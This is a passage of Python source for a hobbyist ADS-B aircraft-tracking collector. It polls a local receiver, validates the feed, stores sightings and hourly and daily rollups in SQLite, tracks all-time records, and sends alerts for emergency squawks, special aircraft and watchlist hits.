            SET value = ?, icao = ?, callsign = ?, aircraft_type = ?, set_at = ?, extra = ?
            WHERE record_type = ?
        """, (new_value, ac.get("hex", ""), ac.get("callsign", ""),
              ac.get("aircraft_type", ""), now, extra, record_type))
        return True
    if (beats == "gt" and new_value > stored) or (beats == "lt" and new_value < stored):
        if confirm and not confirm():
            return False
        conn.execute("""
            UPDATE stats_records
            SET value = ?, icao = ?, callsign = ?, aircraft_type = ?, set_at = ?, extra = ?
            WHERE record_type = ?
        """, (new_value, ac.get("hex", ""), ac.get("callsign", ""),
              ac.get("aircraft_type", ""), now, extra, record_type))
        # New record! Fire notification. Formatted label like
        # "Fastest ever: 612 kt by UAL1234 (B738)"
        _fire_new_record_notification(record_type, new_value, stored, ac, extra)
        return True
    return False


# Mapping of record_type to a human label and unit suffix, for notification
# body formatting. The record_type values come from _update_record callers.
_RECORD_LABELS = {
    "fastest_ever":             ("Fastest aircraft ever",     "kt"),
    "highest_altitude_ever":    ("Highest altitude ever",     "ft"),
    "lowest_altitude_ever":     ("Lowest altitude ever",      "ft"),
    "furthest_ever":            ("Furthest aircraft ever",    ""),   # unit in extra
    "peak_simultaneous_ever":   ("Peak simultaneous aircraft", ""),
    "longest_track_ever":       ("Longest continuous track",  ""),
}


def _fire_new_record_notification(record_type: str, new_value: float,
                                   old_value: float, ac: Dict, extra: str) -> None:
    """Format and fire a new_record notification. Best-effort."""
    label, unit = _RECORD_LABELS.get(record_type, (record_type, ""))
    if record_type == "furthest_ever":
        unit = extra or "mi"
    if record_type == "peak_simultaneous_ever":
        # extra is blank, value is a count; callsign carries the "N aircraft" label
        value_str = f"{int(new_value)} aircraft"
    elif unit in ("kt", "ft"):
        value_str = f"{int(round(new_value))} {unit}"
    else:
        value_str = f"{new_value:.1f} {unit}".strip()

    # "by UAL1234 (B738)" tag when we have aircraft context
    who = ""
    callsign = (ac.get("callsign") or "").strip()
    hex_code = (ac.get("hex") or "").upper()
    a_type = (ac.get("aircraft_type") or "").strip()
    if record_type != "peak_simultaneous_ever":
        if callsign or hex_code:
            who = f" by {callsign or hex_code}"
            if a_type:
                who += f" ({a_type})"

    title = f"New record: {label}"
    body = (f"{label}: {value_str}{who}. "
            f"Previous record: {int(round(old_value))}.")
    _safe_notify("new_record", title, body,
                 priority="high", tags=["trophy"],
                 aircraft_icao=hex_code or None,
                 click_route="stats")


# =============================================================================
# Main Collection Cycle
# =============================================================================

def fetch_and_store(config: Dict, watchlist_lookup: Dict):
    """One poll cycle, then the notifications it raised (see _poll_notifications).
    v3.4.178: notes when the poll started, and a poll that raises (a database
    or disk error while storing) for the Collector card; a poll that ends
    normally clears it."""
    global _last_poll_at, _save_error
    _last_poll_at = time.monotonic()
    _poll_notifications.pending = []
    try:
        _poll_once(config, watchlist_lookup)
        _save_error = None
    except Exception as e:
        _note_poll_error(e)
        raise
    finally:
        pending, _poll_notifications.pending = _poll_notifications.pending, None
        for event, title, body, kwargs in pending:
            _safe_notify(event, title, body, **kwargs)


def _poll_once(config: Dict, watchlist_lookup: Dict):
    """
    One poll cycle:
      1. Fetch all aircraft from receiver
      2. Store every aircraft in all_sightings
      3. Tag military matches → military_sightings
      4. Tag watchlist matches → watchlist_sightings
      5. Clean up old data per retention settings
    """
    receiver = config["receiver"]
    url = f"http://{receiver['ip']}:{receiver['port']}{receiver['path']}"
    db_path = config["data"]["db_file"]
    now = int(time.time())

    # Fetch
    global _consecutive_failed_polls, _offline_notified, _last_offline_reason
    notif_cfg = (config.get("notifications") or {})
    offline_threshold = int(
        (notif_cfg.get("receiver_offline") or {}).get("consecutive_failed_polls", 5)
    )
    try:
        resp = requests.get(url, timeout=10)
        resp.raise_for_status()
        # v3.4.40: validate the response actually looks like ADS-B data
        # before falling through to a generic JSON parse error. The
        # symptom this catches: the configured receiver URL is being
        # served by something OTHER than the expected ADS-B feed
        # (Aerodrome's synthetic feeder failed to start and a different
        # app on the same port is responding, or the user pointed the
        # config at the wrong service). The other service returns
        # HTTP 200 with HTML or non-ADS-B JSON, the collector's old
        # path tried to parse it and surfaced "Expecting value: line 1
        # column 1 (char 0)" — accurate but unhelpful.
        content_type = resp.headers.get("Content-Type", "").lower()
        body_prefix = resp.text[:1].strip() if resp.text else ""
        if "html" in content_type or body_prefix in ("<",):
            raise _NonAdsbResponse(
                f"Receiver URL returned {content_type or 'HTML'} content — "
                f"this URL is reachable but isn't an ADS-B feed. "
                f"Check that the configured port matches the feed source "
                f"(on demo installs, see 'systemctl status aerodrome-synthetic-feeder')."
            )
        try:
            data = resp.json()
        except ValueError:
            raise _NonAdsbResponse(
                f"Receiver URL returned non-JSON content "
                f"({len(resp.text)} bytes, first 60 chars: {resp.text[:60]!r}). "
                f"Check that the configured port matches the feed source."
            )
        # Shape check: dump1090-fa returns {now, aircraft: [...], messages}.
        # Other JSON endpoints might return 200 with {error: ...} or similar.
        if isinstance(data, dict) and "aircraft" not in data:
            raise _NonAdsbResponse(
                f"Receiver URL returned JSON without an 'aircraft' key "
                f"(got keys: {sorted(data.keys())[:6]}). "
                f"Is the configured URL pointing at an ADS-B feed?"
            )
        raw_list = data.get("aircraft", []) if isinstance(data, dict) else (data if isinstance(data, list) else [])
    except _NonAdsbResponse as e:
        logger.error(str(e))
        _consecutive_failed_polls += 1
        _last_offline_reason = str(e)
        # v3.4.42: after 3 consecutive non-ADS-B errors, attempt auto-recovery
        # via the demo-mode port-fallback chain. Once per process lifetime
        # (the function's internal guard), gated on demo mode + feeder unit
        # existing. If recovery succeeds, mutate-in-memory means the next
        # poll uses the new URL — we reset the streak counter so the status
        # card clears cleanly. If recovery fails (all ports taken, sudoers
        # not refreshed, etc), fall through to the existing notification
        # path and let the user intervene manually.
        if _consecutive_failed_polls >= _NON_ADSB_RECOVERY_THRESHOLD:
            recovered_port = _attempt_demo_port_recovery(config)
            if recovered_port is not None:
                _consecutive_failed_polls = 0
                _last_offline_reason = ""
                # Skip the rest of this poll cycle's offline-notification
                # check below — we just took recovery action; let the
                # next poll evaluate fresh state.
                return
        if _consecutive_failed_polls >= offline_threshold and not _offline_notified:
            _safe_notify(
                "receiver_offline",
                "Receiver returning non-ADS-B data",
                f"Aerodrome is reaching the receiver URL at "
                f"{receiver['ip']}:{receiver['port']} but the content isn't an "
                f"ADS-B feed. {e}",
                priority="high",
                tags=["warning"],
                click_route="status",
            )
            _offline_notified = True
        return
    except requests.ConnectionError as e:
        logger.error(f"Cannot connect to receiver at {url}")
        _consecutive_failed_polls += 1
        _last_offline_reason = f"ConnectionError: {e}"
        if _consecutive_failed_polls >= offline_threshold and not _offline_notified:
            _safe_notify(
                "receiver_offline",
                "Receiver offline",
                f"Aerodrome hasn't reached the ADS-B receiver "
                f"at {receiver['ip']}:{receiver['port']} for "
                f"{_consecutive_failed_polls} consecutive polls. Last error: {_last_offline_reason}",
                priority="high",
                tags=["warning"],
                click_route="status",
            )
            _offline_notified = True
        return
    except Exception as e:
        logger.error(f"Fetch error: {e}")
        _consecutive_failed_polls += 1
        _last_offline_reason = str(e)
        if _consecutive_failed_polls >= offline_threshold and not _offline_notified:
            _safe_notify(
                "receiver_offline",
                "Receiver offline",
                f"Aerodrome is getting errors from the receiver at "
                f"{receiver['ip']}:{receiver['port']}. Last error: {e}",
                priority="high",
                tags=["warning"],
                click_route="status",
            )
            _offline_notified = True
        return

    # Poll succeeded. If we'd previously declared it offline, fire recovered.
    if _offline_notified:
        _safe_notify(
            "receiver_recovered",
            "Receiver recovered",
            f"The ADS-B receiver at {receiver['ip']}:{receiver['port']} "
            f"is reachable again after {_consecutive_failed_polls} failed polls.",
            priority="default",
            tags=["white_check_mark"],
            click_route="status",
        )
        _offline_notified = False
    _consecutive_failed_polls = 0
    _last_offline_reason = ""

    if _track_feed(db_path, resp.text, data, len(raw_list)):
        # v3.4.178: the same answer as the last poll (see _track_feed). Cleanup
        # still runs, as on a quiet poll.
        run_due_cleanup(db_path, config["retention"])
        return

    if not raw_list:
        logger.debug("No aircraft from receiver")
        # v3.4.171: a quiet sky still ages data out (cleanup used to wait for
        # the next poll with aircraft in it).
        run_due_cleanup(db_path, config["retention"])
        return

    conn = _open_db_conn(db_path)
    all_count = 0
    mil_count = 0
    watch_count = 0
    stored_points = []      # (icao, callsign, lat, lon, altitude) → takeoff/landing detection

    # v3.4.138: before normalize() reads it, fill the hexdb type-code cache
    # for aircraft the feed gives no type code (stock readsb, dump1090-fa).
    _warm_type_codes(conn, raw_list)

    # v3.4.141: one transaction for the whole poll (as before), and a
    # savepoint per aircraft so a record that still manages to raise is
    # rolled back and skipped instead of aborting every aircraft's writes.
    if not conn.in_transaction:
        conn.execute("BEGIN")
    for raw in raw_list:
        if not isinstance(raw, dict):
            continue
        raw = _sanitize_feed_record(raw)
        counts = (all_count, mil_count, watch_count)
        point = None
        conn.execute("SAVEPOINT poll_aircraft")
        try:
            ac = normalize(raw)
            if not ac["hex"]:
                continue
            _check_type_against_flight(conn, raw, ac)

            # Store in all_sightings
            conn.execute("""
                INSERT INTO all_sightings
                (icao, callsign, speed, lat, lon, altitude, aircraft_type, type_desc, seen_at, squawk)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (ac["hex"], ac["callsign"], ac["speed"], ac["lat"], ac["lon"],
                  ac["altitude"], ac["aircraft_type"], ac["type_desc"], now, ac["squawk"]))
            all_count += 1
            point = (ac["hex"], ac["callsign"], ac["lat"], ac["lon"], ac["altitude"])
            stored_points.append(point)

            # v2.50.0: also upsert into the hourly rollup. Per-aircraft-per-hour
            # row that aggregates count + first/last + extremes + last-state
            # for the queries that originally backed the All tab page render
            # (since Phase 1D, the same aggregates back Search and Stats).
            # See design doc section 5 (Option A — online populate) for the
            # rationale; tl;dr is that the write amplification is small (one
            # extra UPSERT per poll per aircraft) and avoids the UNION-with-
            # current-hour complexity a batch-rollup approach would force on
            # read paths.
            #
            # Conflict resolution per column:
            #   callsign / aircraft_type / type_desc / last_squawk:
            #       COALESCE(NULLIF(excluded.x, ''), table.x)
            #       — keep the new value if non-empty, else preserve existing
            #   sighting_count: incremented
            #   first_seen_at: MIN — first sighting in hour wins
            #   last_seen_at: always overwritten — most recent observation
            #   last_lat/lon/altitude/speed: most recent NON-NULL observation
            #       (v3.4.141 — a position-less poll used to blank them, so
            #       edge aircraft dropped out of the range rose/histogram)
            #   min_altitude, max_altitude, max_speed:
            #       MIN/MAX — extremes preserved across the hour
            hour_bucket = (now // 3600) * 3600
            # v2.87.1: also compute min_nonzero_altitude — the per-bucket
            # minimum altitude across non-zero observations only. None when
            # this poll's altitude is null or zero (taxi/ground/no data);
            # the conflict resolution below skips nulls so existing
            # bucket values survive. Source for the Stats lowest_altitude
            # card; see migration v5 docstring for the why-not-min_altitude
            # rationale.
            _alt = ac["altitude"]
            _alt_nonzero = _alt if (_alt is not None and _alt > 0) else None
            conn.execute("""
                INSERT INTO sightings_hourly (
                    icao, hour_bucket, callsign, aircraft_type, type_desc,
                    sighting_count, first_seen_at, last_seen_at,
                    last_lat, last_lon, last_altitude, last_speed,
                    min_altitude, max_altitude, max_speed, last_squawk,
                    min_nonzero_altitude
                ) VALUES (?, ?, ?, ?, ?, 1, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ON CONFLICT (icao, hour_bucket) DO UPDATE SET
                    callsign       = COALESCE(NULLIF(excluded.callsign, ''),       sightings_hourly.callsign),
                    aircraft_type  = COALESCE(NULLIF(excluded.aircraft_type, ''),  sightings_hourly.aircraft_type),
                    type_desc      = COALESCE(NULLIF(excluded.type_desc, ''),      sightings_hourly.type_desc),
                    sighting_count = sightings_hourly.sighting_count + 1,
                    last_seen_at   = excluded.last_seen_at,
                    last_lat       = COALESCE(excluded.last_lat,      sightings_hourly.last_lat),
                    last_lon       = COALESCE(excluded.last_lon,      sightings_hourly.last_lon),
                    last_altitude  = COALESCE(excluded.last_altitude, sightings_hourly.last_altitude),
                    last_speed     = COALESCE(excluded.last_speed,    sightings_hourly.last_speed),
                    last_squawk    = COALESCE(NULLIF(excluded.last_squawk, ''),    sightings_hourly.last_squawk),
                    min_altitude   = CASE
                        WHEN excluded.min_altitude IS NULL THEN sightings_hourly.min_altitude
                        WHEN sightings_hourly.min_altitude IS NULL THEN excluded.min_altitude
                        ELSE MIN(sightings_hourly.min_altitude, excluded.min_altitude)
                    END,
                    max_altitude   = CASE
                        WHEN excluded.max_altitude IS NULL THEN sightings_hourly.max_altitude
                        WHEN sightings_hourly.max_altitude IS NULL THEN excluded.max_altitude
                        ELSE MAX(sightings_hourly.max_altitude, excluded.max_altitude)
                    END,
                    max_speed      = CASE
                        WHEN excluded.max_speed IS NULL THEN sightings_hourly.max_speed
                        WHEN sightings_hourly.max_speed IS NULL THEN excluded.max_speed
                        ELSE MAX(sightings_hourly.max_speed, excluded.max_speed)
                    END,
                    min_nonzero_altitude = CASE
                        WHEN excluded.min_nonzero_altitude IS NULL THEN sightings_hourly.min_nonzero_altitude
                        WHEN sightings_hourly.min_nonzero_altitude IS NULL THEN excluded.min_nonzero_altitude
                        ELSE MIN(sightings_hourly.min_nonzero_altitude, excluded.min_nonzero_altitude)
                    END
            """, (
                ac["hex"], hour_bucket, ac["callsign"] or "",
                ac["aircraft_type"] or "", ac["type_desc"] or "",
                now, now,                                    # first_seen_at, last_seen_at
                ac["lat"], ac["lon"], ac["altitude"], ac["speed"],  # last_*
                ac["altitude"], ac["altitude"], ac["speed"],  # min_alt, max_alt, max_speed
                ac["squawk"] or "",
                _alt_nonzero,                                # v2.87.1: min_nonzero_altitude
            ))

            # v2.88.0: per-aircraft per-day session tracking. Reads the
            # existing row, decides whether this poll continues the
            # current session or starts a new one (gap >
            # `_session_gap_min` minutes ends a session), promotes to
            # best-of-day if the in-flight session is now the longest,
            # writes back via INSERT OR REPLACE. This is the read path
            # for the Stats `longest_track` card and its drill panel —
            # the previous all_sightings Python walk read 950K+ rows
            # per Stats render; this rollup turns it into ORDER BY DESC
            # LIMIT 1 over ~50-200 rows/day.
            #
            # Two queries per aircraft per poll (SELECT + INSERT OR
            # REPLACE). Considered a single ON CONFLICT DO UPDATE
            # like sightings_hourly does, but the gap-detection logic
            # would require repeating the same CASE expression four
            # times in the SET clause (current_start, best_start,
            # best_end, best_duration all need the "did we just gap?"
            # decision). Two queries with Python branching is roughly
            # half the line count and substantially more readable —
            # and at 50 aircraft × 20s polls × 2 queries it's ~5
            # queries/sec/process, well below SQLite's noise floor.
            #
            # Day-bucket alignment is local-tz (not UTC like the other
            # rollups) — see migration v6 docstring for the rationale.
            # Sessions split only at local midnight, when traffic is
            # minimal, matching the user's mental model of "today".
            day_bucket = _local_day_bucket(now)
            gap_sec = _session_gap_min * 60
            existing = conn.execute(
                "SELECT current_session_start, current_session_last, "
                "       best_session_start, best_session_end, best_session_duration, "
                "       callsign, aircraft_type "
                "FROM aircraft_track_daily WHERE icao=? AND day_bucket=?",
                (ac["hex"], day_bucket)
            ).fetchone()
            if existing is None or now - existing[1] > gap_sec:
                # New row OR gap detected: start a fresh in-flight session.
                atd_cur_start = now
                atd_cur_last = now
            else:
                # Continue the existing session.
                atd_cur_start = existing[0]
                atd_cur_last = now
            atd_cur_dur = atd_cur_last - atd_cur_start
            if existing is None or atd_cur_dur > existing[4]:
                # First sighting today, or in-flight session has now
                # exceeded the previous best.
                atd_best_start = atd_cur_start
                atd_best_end = atd_cur_last
                atd_best_dur = atd_cur_dur
            else:
                # Earlier session (closed or in-flight) is still longest.
                atd_best_start = existing[2]
                atd_best_end = existing[3]
                atd_best_dur = existing[4]
            # Callsign and aircraft_type: latest non-empty wins, matching
            # the COALESCE-NULLIF pattern in the sightings_hourly UPSERT
            # above. Empty strings (no callsign reported on this poll)
            # preserve whatever was previously stored.
            atd_new_callsign = (ac["callsign"] or "").strip()
            atd_new_type = (ac["aircraft_type"] or "").strip()
            if existing is None:
                atd_callsign_out = atd_new_callsign
                atd_type_out = atd_new_type
            else:
                atd_callsign_out = atd_new_callsign or (existing[5] or "")
                atd_type_out = atd_new_type or (existing[6] or "")
            conn.execute("""
                INSERT OR REPLACE INTO aircraft_track_daily (
                    icao, day_bucket, callsign, aircraft_type,
                    current_session_start, current_session_last,
                    best_session_start, best_session_end, best_session_duration
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                ac["hex"], day_bucket, atd_callsign_out, atd_type_out,
                atd_cur_start, atd_cur_last,
                atd_best_start, atd_best_end, atd_best_dur,
            ))

            # v2.48.0: emergency-squawk edge detection. We fire an
            # emergency_squawk event when an aircraft's current squawk is
            # 7500/7600/7700 AND the previous observation we have of this
            # ICAO was either absent (fresh appearance) or a DIFFERENT
            # squawk. That way a plane circling in range with a stuck 7700
            # fires once, not every minute. Per-ICAO cooldown in the
            # notifier (default 60min) adds belt-and-suspenders protection.
            #
            # _last_squawk_by_icao is process-local; on restart, ongoing
            # emergency squawkers fire once — which is the correct default
            # (the operator probably wants to know there's an active
            # emergency after a service restart).
            cur_sq = ac["squawk"] or ""
            prev_sq = _last_squawk_by_icao.get(ac["hex"], "")
            if cur_sq in _EMERGENCY_SQUAWK_LABELS and cur_sq != prev_sq:
                label = _EMERGENCY_SQUAWK_LABELS[cur_sq]
                callsign = (ac["callsign"] or "").strip() or ac["hex"]
                type_desc = ac.get("aircraft_type") or "unknown type"
                alt_str = f"{ac['altitude']:,} ft" if ac.get("altitude") else "altitude unknown"
                _safe_notify(
                    "emergency_squawk",
                    f"Emergency squawk {cur_sq} - {callsign}",
                    f"{callsign} ({ac['hex']}) is squawking {cur_sq} ({label}). "
                    f"Type: {type_desc}. Altitude: {alt_str}.",
                    priority="high",
                    tags=["rotating_light"],
                    aircraft_icao=ac["hex"],
                    click_route="live",
                    track_url=_build_track_url(
                        ac["hex"],
                        receiver.get("track_link_provider") or "airplanes_live",
                    ),
                )
            # Update the tracker regardless — we want to know what the
            # aircraft was squawking last poll no matter whether it was
            # emergency or normal.
            _last_squawk_by_icao[ac["hex"]] = cur_sq

            # v2.51.0: full UPSERT to maintain denormalized search-feature columns.
            # Replaces the old INSERT OR IGNORE pattern. On insert, populate
            # everything we know about this first sighting. On conflict (row
            # already exists), update last_callsign / aircraft_type / last_lat /
            # last_lon / last_seen_at / sighting_count to reflect this newer
            # sighting. first_seen_at, first_callsign, first_aircraft_type are
            # NEVER touched on conflict — those capture the first-ever sighting
            # by definition and remain immutable.
            #
            # Flavor C: fts_dirty is set to 1 on INSERT (new row needs FTS
            # entry) or whenever an FTS-indexed field changes on UPDATE.
            # Routine sighting_count bumps don't touch fts_dirty. The
            # cycle-end flush below clears these by syncing FTS5.
            from countries import country_for_icao
            from designators import operator_from_callsign
            from categorize import classify as _categorize
            _cs = (ac["callsign"] or "").strip()
            _atype = ac["aircraft_type"] or ""
            _adesc = ac.get("type_desc") or ""
            _country = country_for_icao(ac["hex"])
            # v2.50.42: derive operator from callsign. Returns the 3-letter
            # ICAO airline designator (e.g. "UAL") when the callsign starts
            # with a recognized airline code, else None. Empty string in the
            # column would tokenize into FTS5 as nothing — but None becomes
            # NULL which the FTS5 join handles cleanly.
            _operator = operator_from_callsign(_cs) or ""
            # v2.60.1: compute distance in canonical km from the aircraft's
            # current position to the configured receiver location. None
            # when receiver isn't configured or aircraft has no position.
            # ORDER BY seen_aircraft.last_distance now sorts the full
            # result set on Search.
            _distance_km = _compute_distance_km(ac.get("lat"), ac.get("lon"))
            # v2.89.0: compute is_military and category BEFORE the
            # seen_aircraft UPSERT so the row's category column reflects
            # the same classification the rest of this poll uses (military
            # status drives military_sightings inserts later in the loop;
            # we cache the result here and reuse it). The category
            # heuristics live in categorize.py — single source of truth
            # shared with migration v7's backfill and the Stats
            # category_mix card's read query.
            is_mil, special_label = is_military(raw, config)
            _category = _categorize(_atype, _adesc, is_mil)
            # Sticky-military rule lives in the SQL ON CONFLICT below: if
            # either the new poll's classification OR the existing row's
            # classification is 'military', the result stays 'military'.
            # That means a feeder flicker (dbFlags missing on one poll)
            # can't downgrade a known military aircraft to commercial.
            # v3.4.62: best_track_seconds is the all-time longest single
            # continuous track (session) for this aircraft, in seconds. We
            # already computed today's best session (atd_best_dur) just above
            # for aircraft_track_daily, so we fold a MAX into this existing
            # UPSERT rather than adding a statement to the hot path. It's a
            # high-water mark: ON CONFLICT keeps the larger of the stored value
            # and today's best, so it never regresses even after the day that
            # set the record ages out of the aircraft_track_daily retention
            # window. COALESCE(..., 0) handles the NULL stored on legacy rows
            # (scalar MAX() returns NULL if any argument is NULL). Like
            # sighting_count, it is intentionally unindexed (see migration v11).
            # v3.4.179: the feed's registration fills the column only while
            # it's empty (hexdb's resolver writes it otherwise); the feed's
            # owner follows the feed. Both are NULL when the feed has none.
            # v3.4.206: the build year follows the same rule as the owner.
            conn.execute("""
                INSERT INTO seen_aircraft (
                    icao, first_seen_at, first_callsign, first_aircraft_type,
                    last_callsign, aircraft_type, aircraft_type_desc, operator, country,
                    last_lat, last_lon, last_distance, last_seen_at, sighting_count,
                    fts_dirty, category, best_track_seconds, registration, feed_owner,
                    year_built
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1, 1, ?, ?, ?, ?, ?)
                ON CONFLICT(icao) DO UPDATE SET
                    registration = COALESCE(NULLIF(registration, ''), excluded.registration),
                    feed_owner = COALESCE(excluded.feed_owner, feed_owner),
                    year_built = COALESCE(excluded.year_built, year_built),
                    last_callsign = COALESCE(NULLIF(excluded.last_callsign, ''), last_callsign),
                    aircraft_type = COALESCE(NULLIF(excluded.aircraft_type, ''), aircraft_type),
                    aircraft_type_desc = COALESCE(NULLIF(excluded.aircraft_type_desc, ''), aircraft_type_desc),
                    operator = COALESCE(NULLIF(excluded.operator, ''), operator),
                    country = COALESCE(excluded.country, country),
                    last_lat = COALESCE(excluded.last_lat, last_lat),
                    last_lon = COALESCE(excluded.last_lon, last_lon),
                    last_distance = COALESCE(excluded.last_distance, last_distance),
                    last_seen_at = excluded.last_seen_at,
                    sighting_count = sighting_count + 1,
                    best_track_seconds = MAX(
                        COALESCE(seen_aircraft.best_track_seconds, 0),
                        excluded.best_track_seconds
                    ),
                    category = CASE
                        WHEN excluded.category = 'military' THEN 'military'
                        WHEN seen_aircraft.category = 'military' THEN 'military'
                        ELSE excluded.category
                    END,
                    fts_dirty = CASE
                        WHEN last_callsign IS NOT COALESCE(NULLIF(excluded.last_callsign, ''), last_callsign) THEN 1
                        WHEN aircraft_type IS NOT COALESCE(NULLIF(excluded.aircraft_type, ''), aircraft_type) THEN 1
                        WHEN aircraft_type_desc IS NOT COALESCE(NULLIF(excluded.aircraft_type_desc, ''), aircraft_type_desc) THEN 1
                        WHEN operator IS NOT COALESCE(NULLIF(excluded.operator, ''), operator) THEN 1
                        WHEN country IS NOT COALESCE(excluded.country, country) THEN 1
                        WHEN COALESCE(registration, '') = '' AND excluded.registration IS NOT NULL THEN 1
                        ELSE fts_dirty
                    END
            """, (ac["hex"], now, _cs, _atype,
                  _cs, _atype, _adesc, _operator, _country,
                  ac.get("lat"), ac.get("lon"), _distance_km, now, _category,
                  atd_best_dur, ac["registration"] or None, ac["feed_owner"] or None,
                  ac.get("year_built")))

            # Update all-time records (Wave 3). Each check is a single SELECT and
            # an UPDATE only on the rare case of a new record. No noticeable cost.
            # Wrapped in try/except so one weird aircraft can't kill the whole poll
            # — the rest of the data still gets saved.
            #
            # Quality filters (see stats quality filters section at top of file):
            # - Skip TIS-B/MLAT pseudo-targets entirely. Their data is relayed
            #   and often inaccurate — they shouldn't set permanent records.
            # - Fastest and highest enforce the type-aware ceilings to reject
            #   transponder glitches (a B763 reporting 1010 kt, a C130 at
            #   120,000 ft). Types with no known class stay permissive.
            # - Fastest also needs the aircraft's previous reading to agree (the
            #   spike check). A first reading can't confirm itself; its next one
            #   can, if that still beats the record.
            # - Slowest is not an all-time record (it would just trend toward
            #   1 kt as more ground noise gets caught), and a low altitude
            #   can't be told from a real one by type, so no filter there.
            try:
                if is_pseudo_icao(ac.get("hex")):
                    pass  # skip all record updates for pseudo-targets
                else:
                    if ac["speed"] is not None and ac["speed"] > 0:
                        cap = speed_ceiling_for_type(ac.get("aircraft_type"))
                        if ac["speed"] <= cap:
                            _update_record(
                                conn, "fastest_ever", ac["speed"], "gt", ac, now,
                                confirm=lambda: _prior_speed_agrees(
                                    conn, ac["hex"], ac["speed"], now, speed_agree_window(
                                        config.get("receiver", {}).get("poll_interval"))))
                    if ac["altitude"] is not None:
                        if altitude_is_plausible(ac.get("aircraft_type"), ac["altitude"]):
                            _update_record(conn, "highest_altitude_ever", ac["altitude"], "gt", ac, now)
                        if ac["altitude"] > 0:
                            _update_record(conn, "lowest_altitude_ever", ac["altitude"], "lt", ac, now)
                    # Furthest — only if we know the receiver's location
                    rx = config.get("receiver", {})
                    if (ac["lat"] is not None and ac["lon"] is not None
                            and rx.get("latitude") is not None and rx.get("longitude") is not None):
                        unit = (rx.get("distance_unit") or "mi").lower()
                        dist = _haversine(rx["latitude"], rx["longitude"],
                                          ac["lat"], ac["lon"], unit)
                        _update_record(conn, "furthest_ever", dist, "gt", ac, now, extra=unit)
            except Exception as e:
                logger.warning(f"Record update failed for {ac.get('hex', '?')}: {e}")

            # Military check — is_mil and special_label were already
            # computed above for the seen_aircraft category column.
            # Reusing them here avoids a second is_military(raw, config)
            # call per aircraft per poll.
            if is_mil:
                conn.execute("""
                    INSERT INTO military_sightings
                    (icao, callsign, speed, lat, lon, altitude, aircraft_type, type_desc, seen_at, special_label, squawk)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """, (ac["hex"], ac["callsign"], ac["speed"], ac["lat"], ac["lon"],
                      ac["altitude"], ac["aircraft_type"], ac["type_desc"], now, special_label, ac["squawk"]))
                mil_count += 1
                # v3.4.6: keep military_hourly rollup current. Same shape as
                # the sightings_hourly upsert above. PK (icao, hour_bucket)
                # collapses repeat polls within an hour into one row;
                # special_label / callsign / aircraft_type are preserved
                # via COALESCE so a later non-empty value updates the row
                # but a NULL/empty value doesn't wipe out an earlier
                # populated one.
                conn.execute("""
                    INSERT INTO military_hourly (
                        icao, hour_bucket, callsign, aircraft_type, type_desc,
                        special_label, sighting_count, first_seen_at, last_seen_at
                    ) VALUES (?, ?, ?, ?, ?, ?, 1, ?, ?)
                    ON CONFLICT (icao, hour_bucket) DO UPDATE SET
                        callsign       = COALESCE(NULLIF(excluded.callsign, ''),       military_hourly.callsign),
                        aircraft_type  = COALESCE(NULLIF(excluded.aircraft_type, ''),  military_hourly.aircraft_type),
                        type_desc      = COALESCE(NULLIF(excluded.type_desc, ''),      military_hourly.type_desc),
                        special_label  = COALESCE(NULLIF(excluded.special_label, ''),  military_hourly.special_label),
                        sighting_count = military_hourly.sighting_count + 1,
                        last_seen_at   = excluded.last_seen_at
                """, (
                    ac["hex"], hour_bucket, ac["callsign"] or "",
                    ac["aircraft_type"] or "", ac["type_desc"] or "",
                    special_label or "",
                    now, now,
                ))
                # Special aircraft notification. Only fires for aircraft listed in
                # military.special_aircraft (the ones with custom labels like
                # "Air Force 1"), not every generic military contact. Cooldown per
                # ICAO suppresses repeat alerts while the aircraft stays in range.
                if special_label:
                    _safe_notify(
                        "special_aircraft",
                        f"Special aircraft: {special_label}",
                        f"{special_label} ({ac['callsign'] or ac['hex']}) "
                        f"is visible to your receiver. "
                        f"Type: {ac.get('aircraft_type') or 'unknown'}. "
                        f"Altitude: {ac.get('altitude') or '?'} ft.",
                        priority="high",
                        tags=["airplane"],
                        aircraft_icao=ac["hex"],
                        click_route="military",
                        track_url=_build_track_url(
                            ac["hex"],
                            receiver.get("track_link_provider") or "airplanes_live",
                        ),
                    )

            # Watchlist check
            watch_label = match_watchlist(raw, watchlist_lookup)
            if watch_label:
                conn.execute("""
                    INSERT INTO watchlist_sightings
                    (icao, callsign, speed, lat, lon, altitude, aircraft_type, type_desc, seen_at, watchlist_label, squawk)
                    VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """, (ac["hex"], ac["callsign"], ac["speed"], ac["lat"], ac["lon"],
                      ac["altitude"], ac["aircraft_type"], ac["type_desc"], now, watch_label, ac["squawk"]))
                watch_count += 1
                # v3.4.6: keep watchlist_hourly rollup current. PK is THREE-way
                # (icao, hour_bucket, watchlist_label) because we need to
                # COUNT(DISTINCT watchlist_label) from the rollup for the
                # watchlist_rules_hit Stats card. Same callsign/type
                # COALESCE preservation as the military path.
                conn.execute("""
                    INSERT INTO watchlist_hourly (
                        icao, hour_bucket, watchlist_label, callsign,
                        aircraft_type, type_desc, sighting_count,
                        first_seen_at, last_seen_at
                    ) VALUES (?, ?, ?, ?, ?, ?, 1, ?, ?)
                    ON CONFLICT (icao, hour_bucket, watchlist_label) DO UPDATE SET
                        callsign       = COALESCE(NULLIF(excluded.callsign, ''),       watchlist_hourly.callsign),
                        aircraft_type  = COALESCE(NULLIF(excluded.aircraft_type, ''),  watchlist_hourly.aircraft_type),
                        type_desc      = COALESCE(NULLIF(excluded.type_desc, ''),      watchlist_hourly.type_desc),
                        sighting_count = watchlist_hourly.sighting_count + 1,
                        last_seen_at   = excluded.last_seen_at
                """, (
                    ac["hex"], hour_bucket, watch_label,
                    ac["callsign"] or "",
                    ac["aircraft_type"] or "", ac["type_desc"] or "",
                    now, now,
                ))
                # Watchlist hit notification. Cooldown per ICAO (default 10 min)
                # prevents a plane circling in range from firing every poll.
                _safe_notify(
                    "watchlist_hit",
                    f"Watchlist: {watch_label}",
                    f"{watch_label} ({ac['callsign'] or ac['hex']}) "
                    f"is visible. Type: {ac.get('aircraft_type') or 'unknown'}. "
                    f"Altitude: {ac.get('altitude') or '?'} ft.",
                    priority="default",
                    tags=["eye"],
